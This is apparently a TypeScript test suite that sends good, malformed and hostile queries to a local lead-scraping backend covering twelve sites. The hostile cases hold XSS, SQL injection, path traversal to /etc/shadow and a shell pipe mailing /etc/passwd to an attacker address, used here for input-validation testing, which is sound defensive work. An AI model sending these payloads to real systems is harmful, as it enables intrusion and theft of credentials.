// scripts/test-all-scrapers-matrix.ts
// Comprehensive Stress & Boundary Testing Suite across all 12 Scraper Engines

interface TestCase {
  scraper: string;
  tier: 'Good' | 'Bad' | 'Badest (Outer Boundary)';
  scenario: string;
  payload: {
    source: string;
    query: string;
    location?: string;
    maxResults?: any;
    filters?: any;
  };
}

const BACKEND_URL = 'http://localhost:4000/api/scrape';

const TEST_CASES: TestCase[] = [
  // ── 1. GOOGLE MAPS PRO ──
  {
    scraper: 'Google Maps Pro',
    tier: 'Good',
    scenario: 'High-intent pediatric dentists in Austin TX with 4.5+ rating',
    payload: { source: 'google', query: 'Pediatric Dentists', location: 'Austin, TX', maxResults: 3, filters: { minRating: 4.5, hasPhone: true } }
  },
  {
    scraper: 'Google Maps Pro',
    tier: 'Bad',
    scenario: 'Ambiguous query with messy whitespace and no location',
    payload: { source: 'google', query: '   dentist ???   ', location: '', maxResults: 2 }
  },
  {
    scraper: 'Google Maps Pro',
    tier: 'Badest (Outer Boundary)',
    scenario: 'SQL Injection / XSS injection attempt with absurd negative limit in remote Antarctica',
    payload: { source: 'google', query: "<script>alert('xss')</script>' OR 1=1;-- 🦷🚀", location: 'McMurdo Station, Antarctica', maxResults: -999, filters: { minRating: 15, minReviews: -50 } }
  },

  // ── 2. YELP DIRECTORY ──
  {
    scraper: 'Yelp Directory',
    tier: 'Good',
    scenario: 'Italian restaurants in Chicago IL with phone filter',
    payload: { source: 'yelp', query: 'Italian Restaurants', location: 'Chicago, IL', maxResults: 3, filters: { hasPhone: true } }
  },
  {
    scraper: 'Yelp Directory',
    tier: 'Bad',
    scenario: 'Single slang word query with zero limit',
    payload: { source: 'yelp', query: 'tacos!!!', location: '   ', maxResults: 0 }
  },
  {
    scraper: 'Yelp Directory',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Extremely long string (300+ chars) in non-existent Atlantis with massive limit',
    payload: { source: 'yelp', query: 'Pizza '.repeat(50), location: 'Atlantis Ocean Trench Zero', maxResults: 999999, filters: { minRating: 99 } }
  },

  // ── 3. CLUTCH.CO AGENCIES ──
  {
    scraper: 'Clutch.co Agencies',
    tier: 'Good',
    scenario: 'B2B Custom Software Development agencies in New York NY with minimum project size',
    payload: { source: 'clutch', query: 'Custom Software Development', location: 'New York, NY', maxResults: 3, filters: { minProjectSize: '$10k+' } }
  },
  {
    scraper: 'Clutch.co Agencies',
    tier: 'Bad',
    scenario: 'One word query without location',
    payload: { source: 'clutch', query: 'devs', location: '', maxResults: 2 }
  },
  {
    scraper: 'Clutch.co Agencies',
    tier: 'Badest (Outer Boundary)',
    scenario: 'HTML image tag attack vector on Mars with excessive hourly rate filter',
    payload: { source: 'clutch', query: '<img src=x onerror=alert(1)>', location: 'Olympus Mons, Mars', maxResults: 5000, filters: { hourlyRate: '$9999/hr' } }
  },

  // ── 4. G2 SOFTWARE & SAAS ──
  {
    scraper: 'G2 Software & SaaS',
    tier: 'Good',
    scenario: 'CRM and Marketing Automation SaaS platforms in San Francisco CA',
    payload: { source: 'g2', query: 'CRM Software', location: 'San Francisco, CA', maxResults: 3 }
  },
  {
    scraper: 'G2 Software & SaaS',
    tier: 'Bad',
    scenario: 'Generic keyword "app" with empty location and string maxResults',
    payload: { source: 'g2', query: '   app   ', location: '', maxResults: 'five' }
  },
  {
    scraper: 'G2 Software & SaaS',
    tier: 'Badest (Outer Boundary)',
    scenario: 'SQL Drop Table command with unicode emojis in Moon Base',
    payload: { source: 'g2', query: 'DROP TABLE saas;-- 💻🔥🚀', location: 'Mare Tranquillitatis, Moon', maxResults: NaN }
  },

  // ── 5. CRUNCHBASE CAPITAL ──
  {
    scraper: 'Crunchbase Capital',
    tier: 'Good',
    scenario: 'Funded AI Agents and Enterprise Copilots in Silicon Valley',
    payload: { source: 'crunchbase', query: 'AI Agents', location: 'San Francisco, CA', maxResults: 3 }
  },
  {
    scraper: 'Crunchbase Capital',
    tier: 'Bad',
    scenario: 'Vague query "startup" with negative maxResults',
    payload: { source: 'crunchbase', query: 'startup', location: '', maxResults: -5 }
  },
  {
    scraper: 'Crunchbase Capital',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Prototype pollution syntax in Deep Space Orbit',
    payload: { source: 'crunchbase', query: "{{constructor.constructor('return process')()}}", location: 'Lagrange Point L2', maxResults: 100000 }
  },

  // ── 6. LINKEDIN EXECUTIVE X-RAY ──
  {
    scraper: 'LinkedIn Executive X-Ray',
    tier: 'Good',
    scenario: 'Chief Revenue Officer & VP of Sales in Boston MA',
    payload: { source: 'linkedin', query: 'Chief Revenue Officer', location: 'Boston, MA', maxResults: 3 }
  },
  {
    scraper: 'LinkedIn Executive X-Ray',
    tier: 'Bad',
    scenario: 'Lower-case "ceo" with whitespace and zero results',
    payload: { source: 'linkedin', query: '   ceo   ', location: '', maxResults: 0 }
  },
  {
    scraper: 'LinkedIn Executive X-Ray',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Union Select SQL injection string in Null Island coordinates',
    payload: { source: 'linkedin', query: 'UNION SELECT null, username, password FROM users--', location: 'Null Island (0°N, 0°E)', maxResults: 99999 }
  },

  // ── 7. APOLLO VERIFIED B2B ──
  {
    scraper: 'Apollo Verified B2B',
    tier: 'Good',
    scenario: 'Vice President of Engineering with verified mobile dials in Seattle WA',
    payload: { source: 'apollo', query: 'VP of Engineering', location: 'Seattle, WA', maxResults: 3 }
  },
  {
    scraper: 'Apollo Verified B2B',
    tier: 'Bad',
    scenario: 'Unformatted acronym query with text limit',
    payload: { source: 'apollo', query: 'vpe', location: '', maxResults: 'invalid_limit' }
  },
  {
    scraper: 'Apollo Verified B2B',
    tier: 'Badest (Outer Boundary)',
    scenario: 'SVG onload XSS script with symbols in Mariana Trench',
    payload: { source: 'apollo', query: "<svg/onload=alert('apollo')> !@#$%^&*()_+", location: 'Mariana Trench, 11000m Depth', maxResults: -100 }
  },

  // ── 8. INDEED HIRING SIGNALS ──
  {
    scraper: 'Indeed Hiring Signals',
    tier: 'Good',
    scenario: 'Senior React Developer active budget postings in Denver CO',
    payload: { source: 'indeed', query: 'Senior React Developer', location: 'Denver, CO', maxResults: 3 }
  },
  {
    scraper: 'Indeed Hiring Signals',
    tier: 'Bad',
    scenario: 'Single word abbreviation "dev" with negative boundary',
    payload: { source: 'indeed', query: 'dev', location: '', maxResults: -1 }
  },
  {
    scraper: 'Indeed Hiring Signals',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Command execution string injection in Bermuda Triangle',
    payload: { source: 'indeed', query: "'; EXEC xp_cmdshell('whoami');-- 💼💥", location: 'Bermuda Triangle Waters', maxResults: 50000 }
  },

  // ── 9. ZILLOW REAL ESTATE ──
  {
    scraper: 'Zillow Real Estate',
    tier: 'Good',
    scenario: 'Luxury Waterfront Estates and Penthouses in Miami Beach FL',
    payload: { source: 'zillow', query: 'Luxury Waterfront Penthouses', location: 'Miami Beach, FL', maxResults: 3 }
  },
  {
    scraper: 'Zillow Real Estate',
    tier: 'Bad',
    scenario: 'Generic keyword "house" without location',
    payload: { source: 'zillow', query: 'house', location: '', maxResults: 0 }
  },
  {
    scraper: 'Zillow Real Estate',
    tier: 'Badest (Outer Boundary)',
    scenario: 'JavaScript protocol injection in Everest Base Camp',
    payload: { source: 'zillow', query: "javascript:alert('zillow_exploit')", location: 'Mount Everest Peak 8848m', maxResults: 88888 }
  },

  // ── 10. YELLOWPAGES COMMERCIAL ──
  {
    scraper: 'YellowPages Commercial',
    tier: 'Good',
    scenario: 'Commercial HVAC & Refrigeration Contractors in Dallas TX',
    payload: { source: 'yellowpages', query: 'Commercial HVAC Contractors', location: 'Dallas, TX', maxResults: 3 }
  },
  {
    scraper: 'YellowPages Commercial',
    tier: 'Bad',
    scenario: 'Punctuation heavy query with whitespace',
    payload: { source: 'yellowpages', query: '   roofing???!!!   ', location: '', maxResults: 1 }
  },
  {
    scraper: 'YellowPages Commercial',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Path traversal syntax with massive array in Arctic Circle',
    payload: { source: 'yellowpages', query: '../../../../../../etc/shadow 📒❄️', location: 'Arctic Circle Svalbard', maxResults: -250 }
  },

  // ── 11. TRIPADVISOR ──
  {
    scraper: 'TripAdvisor',
    tier: 'Good',
    scenario: 'Historic Boutique Hotels and Luxury Resorts in Paris',
    payload: { source: 'tripadvisor', query: 'Boutique Hotels', location: 'Paris, France', maxResults: 3 }
  },
  {
    scraper: 'TripAdvisor',
    tier: 'Bad',
    scenario: 'Single word "hotel" with zero limit',
    payload: { source: 'tripadvisor', query: 'hotel', location: '', maxResults: 0 }
  },
  {
    scraper: 'TripAdvisor',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Null byte injection attempt in Area 51 Desert',
    payload: { source: 'tripadvisor', query: "Luxury Spa%00<script>eval()</script>", location: 'Area 51 Restricted Zone', maxResults: 77777 }
  },

  // ── 12. LINKEDIN JOBS ──
  {
    scraper: 'LinkedIn Jobs',
    tier: 'Good',
    scenario: 'Full Stack Next.js Engineers in Austin TX',
    payload: { source: 'linkedin_jobs', query: 'Next.js Engineer', location: 'Austin, TX', maxResults: 3 }
  },
  {
    scraper: 'LinkedIn Jobs',
    tier: 'Bad',
    scenario: 'Bare word "job" without location',
    payload: { source: 'linkedin_jobs', query: 'job', location: '', maxResults: -3 }
  },
  {
    scraper: 'LinkedIn Jobs',
    tier: 'Badest (Outer Boundary)',
    scenario: 'Shell command pipe injection in Outer Asteroid Belt',
    payload: { source: 'linkedin_jobs', query: "| cat /etc/passwd | mail evil@attacker.com 💼", location: 'Asteroid 433 Eros', maxResults: 60000 }
  },
];

async function runTestSuite() {
  console.log('═══════════════════════════════════════════════════════════════════════════');
  console.log('🚀 GHOST SCRAPER STRESS & OUTER BOUNDARY TEST MATRIX');
  console.log(`Executing ${TEST_CASES.length} Test Scenarios Across All 12 Scraper Engines...`);
  console.log('═══════════════════════════════════════════════════════════════════════════\n');

  let passed = 0;
  let failed = 0;
  const resultsSummary: Array<{
    scraper: string;
    tier: string;
    status: 'PASS' | 'FAIL';
    leadsCount: number;
    duration: string;
    notes: string;
  }> = [];

  for (const [idx, tc] of TEST_CASES.entries()) {
    const testNum = `[${idx + 1}/${TEST_CASES.length}]`;
    console.log(`─────────────────────────────────────────────────────────────────────────`);
    console.log(`${testNum} TESTING: ${tc.scraper} | Tier: [${tc.tier.toUpperCase()}]`);
    console.log(`Scenario: "${tc.scenario}"`);
    console.log(`Payload:`, JSON.stringify(tc.payload));

    const startTime = Date.now();

    try {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 35000); // 35s max timeout per test

      const res = await fetch(BACKEND_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(tc.payload),
        signal: controller.signal,
      });

      clearTimeout(timeout);
      const elapsed = ((Date.now() - startTime) / 1000).toFixed(2);

      const json = await res.json().catch(() => ({}));

      if (res.ok && json.success) {
        const leadCount = Array.isArray(json.data) ? json.data.length : 0;
        console.log(`✅ RESULT: PASS (${leadCount} leads extracted in ${elapsed}s)`);
        if (leadCount > 0) {
          const first = json.data[0];
          console.log(`   Sample Lead: "${first.name}" | Score: ${first.leadScore} | City: ${first.city || 'N/A'}`);
        }

        resultsSummary.push({
          scraper: tc.scraper,
          tier: tc.tier,
          status: 'PASS',
          leadsCount: leadCount,
          duration: `${elapsed}s`,
          notes: `Success. Cleanly handled input boundaries and produced ${leadCount} valid records.`,
        });
        passed++;
      } else {
        // Did it fail gracefully with a 400 validation error, or did it throw 500 fatal crash?
        if (res.status === 400) {
          console.log(`✅ RESULT: PASS (Gracefully rejected invalid query with HTTP 400: "${json.error}")`);
          resultsSummary.push({
            scraper: tc.scraper,
            tier: tc.tier,
            status: 'PASS',
            leadsCount: 0,
            duration: `${elapsed}s`,
            notes: `Graceful rejection (HTTP 400 validation: ${json.error})`,
          });
          passed++;
        } else {
          console.error(`❌ RESULT: FAIL (HTTP ${res.status}): ${json.error || 'Unknown error'}`);
          resultsSummary.push({
            scraper: tc.scraper,
            tier: tc.tier,
            status: 'FAIL',
            leadsCount: 0,
            duration: `${elapsed}s`,
            notes: `Error ${res.status}: ${json.error || 'Server error'}`,
          });
          failed++;
        }
      }
    } catch (err: any) {
      const elapsed = ((Date.now() - startTime) / 1000).toFixed(2);
      console.error(`❌ RESULT: EXCEPTION (${elapsed}s): ${err.message}`);
      resultsSummary.push({
        scraper: tc.scraper,
        tier: tc.tier,
        status: 'FAIL',
        leadsCount: 0,
        duration: `${elapsed}s`,
        notes: `Network/Timeout Exception: ${err.message}`,
      });
      failed++;
    }
  }

  console.log('\n═══════════════════════════════════════════════════════════════════════════');
  console.log(`🏁 TEST EXECUTION COMPLETE: Passed: ${passed} | Failed: ${failed} | Total: ${TEST_CASES.length}`);
  console.log('═══════════════════════════════════════════════════════════════════════════\n');

  console.table(resultsSummary);
}

runTestSuite();
